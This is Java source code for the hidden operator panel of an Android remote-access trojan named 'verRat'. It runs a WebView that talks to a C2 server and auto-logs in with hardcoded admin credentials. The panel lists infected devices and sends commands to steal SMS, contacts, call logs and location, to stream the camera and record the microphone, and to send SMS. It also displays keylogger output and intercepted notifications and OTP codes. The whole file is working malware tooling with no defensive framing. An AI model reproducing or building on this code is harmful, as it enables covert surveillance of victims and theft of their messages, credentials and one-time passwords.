package com.verrat.client.panel;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.*;
import android.webkit.*;
import android.widget.*;

import com.verrat.client.R;
import com.verrat.client.utils.SocketClient;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.IOException;

import okhttp3.*;

/**
 * Hidden in-app control panel.
 * Launched only via secret dialer code or shake trigger.
 * Full-screen WebView that talks to the C2 server API.
 * From here: list bots, send commands, view data.
 */
public class PanelActivity extends Activity {

    private static final String SECRET_PIN = "1234"; // change this
    private WebView webView;
    private boolean authenticated = false;

    public static void launch(Context ctx) {
        Intent i = new Intent(ctx, PanelActivity.class);
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        ctx.startActivity(i);
    }

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);

        // Show PIN dialog first
        showPinDialog();
    }

    private void showPinDialog() {
        EditText et = new EditText(this);
        et.setInputType(
            android.text.InputType.TYPE_CLASS_NUMBER |
            android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD
        );
        et.setHint("PIN");

        new AlertDialog.Builder(this)
            .setTitle("🔐 Access")
            .setView(et)
            .setPositiveButton("OK", (d, w) -> {
                if (SECRET_PIN.equals(et.getText().toString())) {
                    authenticated = true;
                    initPanel();
                } else {
                    Toast.makeText(this, "Wrong PIN", Toast.LENGTH_SHORT).show();
                    finish();
                }
            })
            .setNegativeButton("Cancel", (d, w) -> finish())
            .setCancelable(false)
            .show();
    }

    private void initPanel() {
        // Full-screen WebView
        webView = new WebView(this);
        setContentView(webView);

        WebSettings ws = webView.getSettings();
        ws.setJavaScriptEnabled(true);
        ws.setDomStorageEnabled(true);
        ws.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        ws.setCacheMode(WebSettings.LOAD_NO_CACHE);

        // JS bridge
        webView.addJavascriptInterface(new PanelBridge(this), "Android");
        webView.setWebChromeClient(new WebChromeClient());
        webView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView v, WebResourceRequest r) {
                return false;
            }
        });

        // Load embedded HTML panel
        webView.loadData(buildPanelHtml(), "text/html", "UTF-8");
    }

    @Override
    public boolean onKeyDown(int key, KeyEvent e) {
        if (key == KeyEvent.KEYCODE_BACK && webView != null && webView.canGoBack()) {
            webView.goBack();
            return true;
        }
        return super.onKeyDown(key, e);
    }

    // ── Embedded panel HTML ─────────────────────────────────────────────────
    private String buildPanelHtml() {
        String c2 = SocketClient.C2_BASE_URL; // e.g. http://1.2.3.4:8000
        return "<!DOCTYPE html>" +
        "<html lang='ar' dir='rtl'>" +
        "<head><meta charset='UTF-8'>" +
        "<meta name='viewport' content='width=device-width,initial-scale=1'>" +
        "<title>verRat Panel</title>" +
        "<style>" +
        "*{margin:0;padding:0;box-sizing:border-box;font-family:sans-serif}" +
        "body{background:#050505;color:#fff;min-height:100vh}" +
        ".header{background:#0a0a0a;border-bottom:1px solid #1a1a1a;padding:14px 16px;display:flex;justify-content:space-between;align-items:center}" +
        ".header h1{color:#ff0022;font-size:18px;font-weight:900}" +
        ".header span{color:#555;font-size:12px}" +
        ".stats{display:flex;gap:10px;padding:14px 16px}" +
        ".stat{flex:1;background:#111;border:1px solid #1e1e1e;border-radius:10px;padding:12px;text-align:center}" +
        ".stat .v{font-size:28px;font-weight:900;color:#ff0022}" +
        ".stat .l{font-size:11px;color:#555;margin-top:2px}" +
        ".section{padding:0 16px 16px}" +
        ".section h2{color:#888;font-size:13px;margin-bottom:10px;border-bottom:1px solid #111;padding-bottom:6px}" +
        ".device{background:#111;border:1px solid #1e1e1e;border-radius:10px;padding:14px;margin-bottom:8px}" +
        ".device .name{font-size:14px;font-weight:700;color:#fff}" +
        ".device .meta{font-size:11px;color:#555;margin:4px 0 10px}" +
        ".device .badges{display:flex;flex-wrap:wrap;gap:6px;margin-bottom:10px}" +
        ".badge{padding:3px 10px;border-radius:50px;font-size:11px;font-weight:700}" +
        ".online{background:#00ff4420;color:#00ff44}" +
        ".offline{background:#ff002215;color:#ff4444}" +
        ".root{background:#ff880020;color:#ff8800}" +
        ".cmds{display:grid;grid-template-columns:repeat(3,1fr);gap:6px}" +
        ".cmd{background:#0d0d0d;border:1px solid #1e1e1e;border-radius:8px;padding:10px 4px;text-align:center;cursor:pointer;font-size:11px;color:#aaa;transition:all .15s}" +
        ".cmd:active{border-color:#ff0022;color:#ff0022}" +
        ".cmd .i{font-size:20px;display:block;margin-bottom:4px}" +
        ".log{background:#0a0a0a;border:1px solid #111;border-radius:8px;padding:12px;margin:16px;font-family:monospace;font-size:12px;color:#aaa;max-height:200px;overflow-y:auto;white-space:pre-wrap}" +
        ".tab-bar{display:flex;border-bottom:1px solid #111;background:#080808}" +
        ".tab{flex:1;padding:12px 4px;text-align:center;font-size:12px;color:#555;cursor:pointer;border-bottom:2px solid transparent}" +
        ".tab.a{color:#ff0022;border-bottom-color:#ff0022}" +
        ".panel{display:none;padding-bottom:80px}.panel.a{display:block}" +
        "input,select{width:100%;background:#111;border:1px solid #222;border-radius:8px;padding:10px 12px;color:#fff;font-size:14px;margin-bottom:10px;outline:none}" +
        ".btn{width:100%;padding:13px;background:#ff0022;border:none;border-radius:8px;color:#fff;font-size:15px;font-weight:700;cursor:pointer;margin-top:4px}" +
        ".sms-row{background:#111;border:1px solid #111;border-radius:8px;padding:10px;margin-bottom:6px;font-size:13px}" +
        ".sms-row .addr{color:#ff0022;font-size:11px;margin-bottom:3px}" +
        "</style></head><body>" +

        // Header
        "<div class='header'><h1>&#x1F480; verRat</h1><span id='hstat'>&#x1F534; جاري...</span></div>" +

        // Tabs
        "<div class='tab-bar'>" +
        "<div class='tab a' onclick=\"showTab('bots')\">&#x1F4F1; الأجهزة</div>" +
        "<div class='tab' onclick=\"showTab('data')\">&#x1F4CB; البيانات</div>" +
        "<div class='tab' onclick=\"showTab('send')\">&#x1F4E4; إرسال</div>" +
        "<div class='tab' onclick=\"showTab('log')\">&#x1F4DD; السجل</div>" +
        "</div>" +

        // Panel: Bots
        "<div id='p-bots' class='panel a'>" +
        "<div class='stats'><div class='stat'><div class='v' id='s-online'>0</div><div class='l'>متصل</div></div>" +
        "<div class='stat'><div class='v' id='s-total'>0</div><div class='l'>إجمالي</div></div>" +
        "<div class='stat'><div class='v' id='s-root'>0</div><div class='l'>روت</div></div></div>" +
        "<div class='section'><h2>الأجهزة</h2><div id='bot-list'>جاري التحميل...</div></div>" +
        "</div>" +

        // Panel: Data viewer
        "<div id='p-data' class='panel'>" +
        "<div class='section' style='padding-top:14px'>" +
        "<h2>عرض البيانات</h2>" +
        "<select id='d-bot'><option value=''>-- اختر جهاز --</option></select>" +
        "<select id='d-type'><option value='sms'>SMS</option><option value='contacts'>جهات الاتصال</option><option value='calls'>المكالمات</option><option value='keylogs'>Keylogger</option><option value='notifications'>الإشعارات / OTP</option></select>" +
        "<button class='btn' onclick='loadData()'>تحميل</button>" +
        "<div id='data-view' style='margin-top:12px'></div>" +
        "</div></div>" +

        // Panel: Send SMS / Command
        "<div id='p-send' class='panel'>" +
        "<div class='section' style='padding-top:14px'>" +
        "<h2>إرسال أمر / SMS</h2>" +
        "<select id='c-bot'><option value=''>-- اختر جهاز --</option></select>" +
        "<select id='c-type'>" +
        "<option value='get_sms'>سحب SMS</option>" +
        "<option value='get_contacts'>جهات الاتصال</option>" +
        "<option value='get_calls'>المكالمات</option>" +
        "<option value='get_location'>الموقع</option>" +
        "<option value='camera_start'>بث الكاميرا</option>" +
        "<option value='camera_stop'>إيقاف الكاميرا</option>" +
        "<option value='mic_start'>تسجيل الميك</option>" +
        "<option value='send_sms'>إرسال SMS</option>" +
        "<option value='vibrate'>اهتزاز</option>" +
        "<option value='ping'>Ping</option>" +
        "</select>" +
        "<div id='sms-fields' style='display:none'>" +
        "<input id='sms-num' placeholder='رقم الهاتف' type='tel'>" +
        "<input id='sms-txt' placeholder='نص الرسالة'>" +
        "</div>" +
        "<button class='btn' onclick='sendCmd()'>إرسال</button>" +
        "<div id='cmd-result' class='log' style='margin:12px 0 0;min-height:60px'></div>" +
        "</div></div>" +

        // Panel: Log
        "<div id='p-log' class='panel'>" +
        "<div id='live-log' class='log' style='margin:16px;min-height:300px'></div>" +
        "</div>" +

        // JS
        "<script>" +
        "const C2='" + c2 + "';" +
        "let bots=[];" +
        "let logLines=[];" +

        // log helper
        "function log(msg){logLines.unshift('['+new Date().toLocaleTimeString()+'] '+msg);if(logLines.length>100)logLines.pop();document.getElementById('live-log').textContent=logLines.join('\\n');}" +

        // tabs
        "function showTab(t){document.querySelectorAll('.panel').forEach(p=>p.classList.remove('a'));document.querySelectorAll('.tab').forEach(b=>b.classList.remove('a'));document.getElementById('p-'+t).classList.add('a');event.target.classList.add('a');}" +

        // fetch bots
        "async function loadBots(){try{const r=await fetch(C2+'/api/bots',{credentials:'include'});if(!r.ok){log('HTTP '+r.status);return;}const data=await r.json();bots=data;renderBots(data);}catch(e){log('خطأ: '+e.message);}}" +

        // render bots
        "function renderBots(data){" +
        "const on=data.filter(b=>b.is_online).length;" +
        "document.getElementById('s-online').textContent=on;" +
        "document.getElementById('s-total').textContent=data.length;" +
        "document.getElementById('s-root').textContent=data.filter(b=>b.is_rooted).length;" +
        "document.getElementById('hstat').textContent=(on>0?'὾2':'🔴')+' '+on+' متصل';" +
        // fill selects
        "['d-bot','c-bot'].forEach(id=>{const s=document.getElementById(id);while(s.options.length>1)s.remove(1);data.forEach(b=>{const o=new Option(b.model+' ('+b.bot_id.substring(0,10)+'...)',b.bot_id);s.add(o);});});" +
        // render cards
        "const el=document.getElementById('bot-list');" +
        "if(!data.length){el.innerHTML='<p style=\"color:#555;text-align:center;padding:24px\">لا توجد أجهزة بعد</p>';return;}" +
        "el.innerHTML=data.map(b=>`" +
        "<div class='device'>" +
        "<div class='name'>${b.manufacturer||''} ${b.model||b.bot_id}</div>" +
        "<div class='meta'>${b.bot_id} &bull; ${b.last_seen||''}</div>" +
        "<div class='badges'>" +
        "<span class='badge ${b.is_online?\"online\":\"offline\"}'>${b.is_online?'متصل':'غير متصل'}</span>" +
        "${b.is_rooted?\"<span class='badge root'>ROOT</span>\":''}" +
        "<span class='badge' style='background:#1a1a1a;color:#888'>&#x1F50B; ${b.battery||0}%</span>" +
        "</div>" +
        "<div class='cmds'>" +
        "<div class='cmd' onclick=\"quickCmd('get_sms','${b.bot_id}')\"><span class='i'>&#x1F4AC;</span>SMS</div>" +
        "<div class='cmd' onclick=\"quickCmd('get_contacts','${b.bot_id}')\"><span class='i'>&#x1F464;</span>جهات</div>" +
        "<div class='cmd' onclick=\"quickCmd('get_calls','${b.bot_id}')\"><span class='i'>&#x1F4DE;</span>مكالمات</div>" +
        "<div class='cmd' onclick=\"quickCmd('get_location','${b.bot_id}')\"><span class='i'>&#x1F4CD;</span>موقع</div>" +
        "<div class='cmd' onclick=\"quickCmd('camera_start','${b.bot_id}')\"><span class='i'>&#x1F4F7;</span>كاميرا</div>" +
        "<div class='cmd' onclick=\"quickCmd('vibrate','${b.bot_id}')\"><span class='i'>&#x1F4F3;</span>اهتزاز</div>" +
        "</div></div>" +
        "`).join('');" +
        "}" +

        // quick command from bot card
        "async function quickCmd(type,bot_id){" +
        "log('▶ '+type+' → '+bot_id.substring(0,12)+'...');" +
        "try{const r=await fetch(C2+'/api/bot/'+bot_id+'/command',{method:'POST',headers:{'Content-Type':'application/json'},credentials:'include',body:JSON.stringify({type})});const j=await r.json();log('✔ '+JSON.stringify(j));}" +
        "catch(e){log('✖ '+e.message);}}" +

        // load data
        "async function loadData(){" +
        "const bot=document.getElementById('d-bot').value;" +
        "const dtype=document.getElementById('d-type').value;" +
        "if(!bot){alert('اختر جهازاً أولاً');return;}" +
        "log('὎5 جارٍ تحميل '+dtype+' من '+bot.substring(0,12)+'...');" +
        "try{const r=await fetch(C2+'/api/bot/'+bot+'/data?dtype='+dtype,{credentials:'include'});" +
        "const rows=await r.json();" +
        "const el=document.getElementById('data-view');" +
        "if(!rows.length){el.innerHTML='<p style=\"color:#555;padding:16px\">لا توجد بيانات</p>';return;}" +
        "if(dtype==='sms')el.innerHTML=rows.map(m=>`<div class='sms-row'><div class='addr'>${m.address} &bull; ${m.type}</div>${m.body}</div>`).join('');" +
        "else if(dtype==='contacts')el.innerHTML=rows.map(c=>`<div class='sms-row'><div class='addr'>${c.name}</div>${c.phone}</div>`).join('');" +
        "else if(dtype==='calls')el.innerHTML=rows.map(c=>`<div class='sms-row'><div class='addr'>${c.number} &bull; ${c.type} &bull; ${c.duration}s</div>${c.name||''}</div>`).join('');" +
        "else if(dtype==='keylogs')el.innerHTML=rows.map(k=>`<div class='sms-row'><div class='addr'>${k.app} &bull; ${k.time}</div>${k.text}</div>`).join('');" +
        "else if(dtype==='notifications')el.innerHTML=rows.map(n=>`<div class='sms-row'><div class='addr'>${n.app}${n.is_otp?' ὑ1 OTP: '+n.otp:''}</div><b>${n.title}</b><br>${n.body}</div>`).join('');" +
        "log('✔ '+rows.length+' سجل');" +
        "}catch(e){log('✖ '+e.message);}}" +

        // show/hide SMS fields
        "document.getElementById('c-type').addEventListener('change',function(){" +
        "document.getElementById('sms-fields').style.display=this.value==='send_sms'?'block':'none';});" +

        // send command
        "async function sendCmd(){" +
        "const bot=document.getElementById('c-bot').value;" +
        "const type=document.getElementById('c-type').value;" +
        "if(!bot){alert('اختر جهازاً أولاً');return;}" +
        "let payload={};" +
        "if(type==='send_sms'){payload.number=document.getElementById('sms-num').value;payload.text=document.getElementById('sms-txt').value;}" +
        "log('▶ '+type+' → '+bot.substring(0,12)+'...');" +
        "try{const r=await fetch(C2+'/api/bot/'+bot+'/command',{method:'POST',headers:{'Content-Type':'application/json'},credentials:'include',body:JSON.stringify({type,...payload})});" +
        "const j=await r.json();" +
        "document.getElementById('cmd-result').textContent=JSON.stringify(j,null,2);" +
        "log('✔ تم الإرسال: '+JSON.stringify(j));}" +
        "catch(e){document.getElementById('cmd-result').textContent='خطأ: '+e.message;log('✖ '+e.message);}}" +

        // auto login then load
        "async function init(){" +
        "try{" +
        // try to access API directly (session may exist)
        "let r=await fetch(C2+'/api/bots',{credentials:'include'});" +
        "if(r.status===302||r.status===401||r.status===403){" +
        // auto-login with admin
        "await fetch(C2+'/login',{method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'username=admin&password=verrat2024'});" +
        "}" +
        "loadBots();" +
        "setInterval(loadBots,15000);" +
        "}catch(e){log('فشل الاتصال: '+e.message);}}" +
        "init();" +
        "</script></body></html>";
    }
}
